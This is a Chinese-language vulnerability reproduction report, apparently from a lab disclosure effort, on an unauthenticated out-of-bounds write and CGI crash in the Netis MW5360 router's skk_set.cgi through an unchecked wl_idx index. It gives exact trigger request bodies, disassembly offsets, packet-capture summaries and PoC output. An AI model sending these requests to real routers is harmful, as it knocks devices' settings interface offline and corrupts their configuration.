# VULN-mw5360-29-oobw-settbllist-wlidx —— Netis MW5360 V1.0.1.7563 skk_set.cgi wl_idx 未校验越界写与未认证 DoS（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：`/bin/netis.cgi` 的 `skk_set` → `loop_set` → `setTblList`（0x41653c）把表单字段
  `wl_idx` 用 `atoi()` 转成整数后**不做任何边界检查**，直接按 `wl_idx*0xb98` 计算
  `loop_setTbl` 的 `record` 指针：

  ```
  pMib   = *(u32*)0x43b8e0                              0x416584..0x416588
  rec    = pMib + 0x62c9 + atoi(wl_idx) * 0xb98         0x41658c..0x4165c4
  loop_setTbl(params, entry, 0x43b904 /* mib_wlan_table */, rec)   0x4165e8
  ```

  `wlanNum=6` → 合法 `wl_idx` 只有 0..5（wlan 数组 6 条记录 × 0xb98 = 0x4590 字节，
  数组基址 pMib+0x62c9）。**CWE-787（越界写）/ CWE-129（数组索引未校验）**。
  - `wl_idx=6`（越界一条记录）→ `["SUCCESS"]`，写入落在 wlan 块之后的 MIB 字段上：
    `skk_get.cgi` 读回 `iptvMode "81"`(0x51)、`iptvPort "81"`、`iptvTagEnabled "81"`、
    `vlanNetVid "20817"`(0x5151)、`vlanIptvVid "20817"`、`vlanVoipVid "20817"`
    —— 输入是 `ssid=base64('Q'*16)`，读回的正是 0x51 / 0x5151，越界写实锤。
  - `wl_idx=10` → record 指针在 MIB 映射之外 → SIGSEGV；二进制自带 segv_handler
    （0x407190）在 boa.log 记 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`，CGI 死在
    请求中途（HTTP 200、空 body），留下 `/var/tmp/lock_all.lock`，之后**所有**
    `skk_set.cgi` 请求返回 `["LOCK"]`。
- 入口：未认证 `POST /cgi-bin/skk_set.cgi`，body
  `update_set=1&wl_idx=<n>&ssid=<base64>`。全程不带 Cookie；`skk_get.cgi` 的
  `routerState` 返回 `"login_flag":"0"`（未授权可达）。
  `update_set` 只是 `CGI_SET_FUNC_MAP`（0x43b2a0）第 3 项（0x43b2dc，f1..f4 全 0）——
  它的存在让 `loop_set` 的 f1 分支落空、从而走到 `setTblList`（0x419594）；
  `wl_idx` 和 `ssid` 都不是 setter 名字，只有 `ssid` 命中 wlan 表的描述符。
- 证据：
  - `evidence/VULN-mw5360-29-oobw-settbllist-wlidx.pcap` —— 176 帧真实抓包，
    100004 字节，sha256 `95e1fb2c29791b26dfd86b65ef07eac729aef89daf24e159138b2d1c3d9115a0`，
    本次运行 nonce `RV-fa596359905cd7cb8dc020ea`（PCAP 原始字节里出现 9 次）
  - `poc/vuln-mw5360-29-oobw-settbllist-wlidx.py` —— 独立可跑，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5 (High)**
  （照 VULN-mw5360-23 的计法：只计已验证的「未认证单请求稳定打死 CGI + 锁死
  skk_set.cgi」的 A:H。越界写在数据层可观测地改写了相邻 MIB 字段（iptv/vlan），
  但没有证明能控制流；若把该数据层篡改计为 I:H，向量为
  `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` = 9.1。本报告按 7.5 计。）
- 与同固件其他条目的区别：
  - 不是 `VULN-mw5360-23`（那是 `urlFilterList/comment` 字段 `Base64decode` 后的
    无界 `strcpy` 越过 32 字节 MIB 字段；那条不发 `wl_idx`，越界发生在**字段内**，
    本条根因是 **`setTblList` 对 `wl_idx` 索引无范围检查**，记录指针本身越出数组）
  - 不是 `CVE-2026-152159`（`loop_setTbl` 的 IP 分支 0x415f8c 把 form 值 strcpy 进
    0x100 栈缓冲），不是 `VULN-mw5360-06/22`（`portfw_check` 栈缓冲），
    不是 `VULN-mw5360-09`（`wl_base_set`/`rep_check` 的 Base64decode 栈溢出）
  - 不涉及 `VULN-mw5360-01..04/27/28` 的 setter 表项（tools/wps/wakeup/at/quick/default）

## 2. 前置条件与边界

- **无需认证**：PoC 从始至终不带 Cookie，`skk_get.cgi?...app=routerState` 返回
  `"login_flag":"0"`。`skk_set.cgi` 在 `IGD_CGI_FUN_MAP`（0x43a8c0）里是 `flags=1`，
  `IGD_GetCgiHandler`（0x407900）在该镜像默认 MIB 下放行（与 VULN-mw5360-01 相同
  的认证边界）。
- **无需非默认配置**：容器启动后的出厂 MIB 即可触发（`wlanNum=6`，
  `vlanNetVid=0`，`iptvMode=0`）。
- **"选择器"字段**：`loop_set` 只在本次请求里出现某个 setter 表项名字时才会走
  `setTblList`。本 PoC 选 `update_set`（f1..f4 全 0，无副作用，不会调 shell）。
  `wl_idx`、`ssid` 都不是 setter 名字。
- **`ssid` 是 base64 字段**：wlan 表的 `ssid` 描述符走 `loop_setTbl` 的 type-16
  （Base64）分支（0x416020..0x416064：`Base64decode` 到 0x100 栈缓冲，再
  `strcpy(rec+offset, buf)`）。所以表单里 `ssid` 要 base64 编码（与 Web UI 一致）。
- **边界（在同一镜像的其它全新容器中逐值试过）**：
  - `wl_idx=0` → 正常写 wlan0 的 ssid，`["SUCCESS"]`，`skk_get` 读回
    `"ssid":"YWJjZGVm"`（对照）
  - `wl_idx=6` → `["SUCCESS"]`，越界写命中相邻 MIB 字段（见上）
  - `wl_idx=7/8/9/11` → 均 SIGSEGV（HTTP 200 空 body + segv_handler 行）
  - 正式抓包 run 用的崩溃值是 `wl_idx=10`
- **崩溃后的状态**：`setTblList` 在写之前拿了 `apmib_sem_lock`；进程被 SIGSEGV
  打断后 `/var/tmp/lock_all.lock` 留下（0 字节），此后所有 `skk_set.cgi` 请求
  返回 `["LOCK"]`；boa 本身仍在服务（`/login.html` 仍 200）。
- **仅 `wl_idx` 的值影响 record 指针**：`atoi` 接受负数/超大值（未逐一验证）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （镜像名按 `docker images` 自发现，tag `:1.0.1.7563`；命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs；`/bin/netis.cgi` 为保留 argv[0] 的 host wrapper，实际执行未改动的
  vendor `/bin/netis.cgi.mips`，MIPS32-LE / uClibc，qemu-mipsel-static）
- 容器启动：`docker run -itdP --name mw5360_inj2_8 <镜像>`，
  `docker port mw5360_inj2_8 80/tcp` 得宿主端口 56460
- 容器内观测（lab 特有）：本镜像只 `EXPOSE 80/tcp`，因此 PoC 用
  `docker exec <容器> /hostbin/busybox sh -c "grep -c segv_handler /var/log/boa.log"`
  与 `test -e /var/tmp/lock_all.lock` 读容器内日志/锁文件确认崩溃；
  该步骤只用于 lab 观测。

## 4. 可重跑步骤

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# macOS 垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 全新容器（基线要求：boa.log 无 segv_handler 行、/var/tmp/lock_all.lock 不存在）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E ':1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_inj2_8 "$IMG"
PORT=$(docker port mw5360_inj2_8 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200：
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:$PORT/login.html

# 2) 手动跑 PoC（可选）
python3 poc/vuln-mw5360-29-oobw-settbllist-wlidx.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（写入 MANIFEST 即为 PASS）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-29-oobw-settbllist-wlidx.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-29-oobw-settbllist-wlidx \
    --iface lo0 --capture-port $PORT --max-secs 60 --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-29-oobw-settbllist-wlidx.pcap`，176 帧，100004 字节
- sha256：`95e1fb2c29791b26dfd86b65ef07eac729aef89daf24e159138b2d1c3d9115a0`
- 本次运行 nonce：`RV-fa596359905cd7cb8dc020ea`（`X-Repro-Nonce` 头，PCAP 原始字节里
  共出现 9 次，repro-verify 已校验）
- 逐流摘要（`tshark -r ... -d tcp.port==56460,http -Y http`，全部从 127.0.0.1 临时
  端口发往 127.0.0.1:56460）：
  - frame 5 → 23: `GET /cgi-bin/skk_get.cgi?...app=routerState`，200，`login_flag=0`
  - frame 31 → 51: `GET ...app=all`，200，`"wlanNum":"6"`、`vlanNetVid=0`、`iptvMode=0`
  - frame 60 → 65: `POST /cgi-bin/skk_set.cgi`，body hex
    `7570646174655f7365743d3126776c5f6964783d3026737369643d59574a6a5a47566d`
    = `update_set=1&wl_idx=0&ssid=YWJjZGVm`（对照）→ 200，body `5b2253554343455353225d`
    = `["SUCCESS"]`
  - frame 73 → 91: `GET ...app=all`，200，`"ssid":"YWJjZGVm"`（对照写入成功）
  - frame 100 → 105: `POST /cgi-bin/skk_set.cgi`，body
    `update_set=1&wl_idx=6&ssid=UVFRUVFRUVFRUVFRUVFRUQ%3D%3D`（触发 A，越界写）→ 200
    `["SUCCESS"]`
  - frame 113 → 133: `GET ...app=all`，200，读回 `iptvMode=81`、`iptvPort=81`、
    `iptvTagEnabled=81`、`vlanNetVid=20817`、`vlanIptvVid=20817`、`vlanVoipVid=20817`
    （0x51 / 0x5151 = `ssid` 解码出来的 16 个 `Q`）
  - frame 142 → 146: `POST /cgi-bin/skk_set.cgi`，
    `update_set=1&wl_idx=10&ssid=UVFRUVFRUVFRUVFRUVFRUQ%3D%3D`（触发 B）→ 200，
    **空 body**（CGI 死在打印状态字之前）
  - frame 156 → 161: `POST /cgi-bin/skk_set.cgi`（wl_idx=0 的普通请求）→ 200，
    `5b224c4f434b225d` = `["LOCK"]`
  - frame 169 → 171: `GET /login.html` → 200（boa 本身没死）
- frame 100 的请求头含 `X-Repro-Nonce: RV-fa596359905cd7cb8dc020ea`

### 5.2 关键响应 / 产物

PoC 在本条抓包 run 上的输出（同 nonce）：

```
[PASS] baseline: boa.log has no segv_handler line and no lock_all.lock: segv_count=0 lock=False
[PASS] unauthenticated: routerState login_flag=0 (no Cookie sent): HTTP 200 login_flag=0
[PASS] baseline: skk_get reports wlanNum=6 (valid wl_idx 0..5): HTTP 200 wlanNum=6
[PASS] baseline: vlanNetVid/iptvMode are not the Q-write values yet: vlanNetVid=0 iptvMode=0
[PASS] control: update_set=1&wl_idx=0&ssid=base64('abcdef') -> ["SUCCESS"], no segv: HTTP 200 body='["SUCCESS"]' segv_count 0->0 ssid=YWJjZGVm
[PASS] control: wlan[0].ssid changed to YWJjZGVm (wl_idx path really writes): ssid=YWJjZGVm
[PASS] trigger A: update_set=1&wl_idx=6&ssid=base64('Q'*16) -> ["SUCCESS"], no segv yet: HTTP 200 body='["SUCCESS"]' segv_count 0->0
[PASS] trigger A: MIB fields after the wlan array now hold the 'Q' bytes (iptvMode=81=0x51, vlanNetVid=20817=0x5151): vlanNetVid=20817 iptvMode=81 iptvPort=81
[PASS] trigger B: update_set=1&wl_idx=10 does not return ["SUCCESS"] (CGI dies): HTTP 200 body=''
[PASS] trigger B: boa.log gains skk_set.cgi segv_handler line: segv_count 0->1 tail=19:19:05 ----------[update_set=1]----------- |  |  |  | 19:19:05 ----------[update_set=1]----------- |  |  | ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] trigger B: /var/tmp/lock_all.lock left behind by the dead CGI: lock=True
[PASS] post-crash: next skk_set.cgi request returns ["LOCK"]: HTTP 200 body='["LOCK"]'
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS ...
```

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- `skk_set`（0x419790）→ `loop_set`（0x4193b4）遍历 setter 表 `CGI_SET_FUNC_MAP`
  0x43b2a0（20 字节表项 `{name, f1, f2, f3, f4}`）。`update_set` 表项在 0x43b2dc，
  f1..f4 全 0：loop_set 的 `f1 == 0` 分支（0x41948c→0x419494 的 `beqz`）不调用它，
  直接走到 0x419594 的 `setTblList(params, &entry)`。
- `setTblList`（0x41653c）：
  - 0x416568 `get_form_value(params, "wl_idx")`（字符串 0x427b10）
  - 非空时：0x416584 `pMib = *(u32*)0x43b8e0`；0x41658c `s0 = pMib + 0x62c9`；
    0x416594 `atoi(wl_idx)`；0x4165a4..0x4165c4 乘 0xb98（2968，即 wlan 记录长度）；
    0x4165c8 存 `rec`；0x4165cc..0x4165e8
    `loop_setTbl(params, entry, 0x43b904 /* mib_wlan_table */, rec)`
  - **全程没有对 `atoi` 的结果做上界/下界/符号比较**（没有任何与 `wlanNum` 的比较）
- `loop_setTbl`（0x41552c）的 type-16（Base64）分支 0x416020..0x416064：
  `Base64decode($fp+0x40, value)` → `strcpy(rec + descriptor.offset, $fp+0x40)`
  —— 写入地址 = `rec + offset`；`rec` 越界时，写入随之越界。
- 越界写实证（数据层）：`wl_idx=6` 时 `rec = pMib + 0x62c9 + 6*0xb98 = pMib + 0xa859`，
  写入落在 wlan 数组之后，`skk_get` 读回的 `iptvMode/iptvPort/iptvTagEnabled`
  成 0x51、`vlanNetVid/vlanIptvVid/vlanVoipVid` 成 0x5151，与输入 `base64('Q'*16)` 一致。
- 崩溃实证：`wl_idx=10` → `rec = pMib + 0x62c9 + 10*0xb98 = pMib + 0xd6b9` 在映射外 →
  SIGSEGV；二进制自带 `segv_handler`（0x407190）打印
  `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（boa.log 新增 1 行，segv_count 0→1）；
  本镜像字符串里有 `/tmp/lock_all.lock` 与 `["LOCK"]`（0x… 见 .strings），
  与实测 `/var/tmp/lock_all.lock`（/tmp→/var/tmp 的符号链接）和 `["LOCK"]` 响应一致。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 读容器 boa.log + lock 文件 + wlanNum | 无 segv 行、无 lock、wlanNum=6 | segv_count=0，lock=False，wlanNum=6 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 | `update_set=1&wl_idx=0&ssid=YWJjZGVm` | `["SUCCESS"]`，无 segv，ssid 读回 | `["SUCCESS"]`，`ssid=YWJjZGVm` |
| 触发 A | `update_set=1&wl_idx=6&ssid=base64('Q'*16)` | `["SUCCESS"]`，MIB 相邻字段 = 0x51/0x5151 | `["SUCCESS"]`，iptvMode=81，vlanNetVid=20817 |
| 触发 B | `update_set=1&wl_idx=10&ssid=base64('Q'*16)` | HTTP 200 空 body，segv_handler +1，lock 出现 | 空 body，segv 0→1，lock=True |
| 崩溃后 | 再发普通 skk_set | `["LOCK"]` | `["LOCK"]` |
| 存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「未登录成语境 + 对照正常写入 + `wl_idx=6` 越界写可读回 + `wl_idx=10`
稳定崩掉 CGI + 崩后 `["LOCK"]` + PCAP 含本次 nonce」→ PASS（`repro-verify.sh` 严格判读）。

## 7. 没测 / 未成功的部分（如实边界）

- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机相同代码路径。
- **未证明控制流（不声称 RCE）**：越界写只证到「能改写 wlan 数组后相邻的 MIB 字段」；
  能否借 `wl_idx`/`ssid` 长度精确改到函数指针或返回地址未做，也未做 ROP。
- **未逐值枚举崩溃边界**：正式抓包 run 只用了 `wl_idx=10`；另起容器中试过 `7/8/9/11`
  均 SIGSEGV（无抓包）；`wl_idx` 为负数、超大值（atoi 溢出）未逐一测试。
- **未枚举其它 setter 选择器**：只用 `update_set`（f1..f4 全 0）作为进入
  `setTblList` 的开关；其它 setter 名字（如 `wps_set`）是否同样可达此路径未测。
- **未测崩溃后的恢复条件**：`/var/tmp/lock_all.lock` 删除后 skk_set 是否恢复未做。
- **未测 MIB 持久化影响**：越界写改掉的 iptv/vlan 字段是否会被 apmib 落盘未测。
- **未测 wl_base_set 的 wl_idx/3 索引**：`wl_base_set` 里还有一处用 `wl_idx/3`
  的索引（0x418960 起），那是另一条路径，本轮只做了 `setTblList` 这条。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- 同固件其他交付：`REPORT-VULN-mw5360-23-oobw-urlfilter-comment.md`（同 `loop_setTbl`
  type-16 分支的字段溢出）、`REPORT-VULN-mw5360-09-stkof-wlbase-ssid.md`（`wl_base_set`
  的 Base64decode 栈溢出）、`REPORT-CVE-2026-152159*`（`loop_setTbl` IP 分支栈溢出）
- 相关公开 CVE 背景：`CVE-2026-144285`（隐藏 CGI）、`VULN-mw5360-27/28`（本次同批交付）
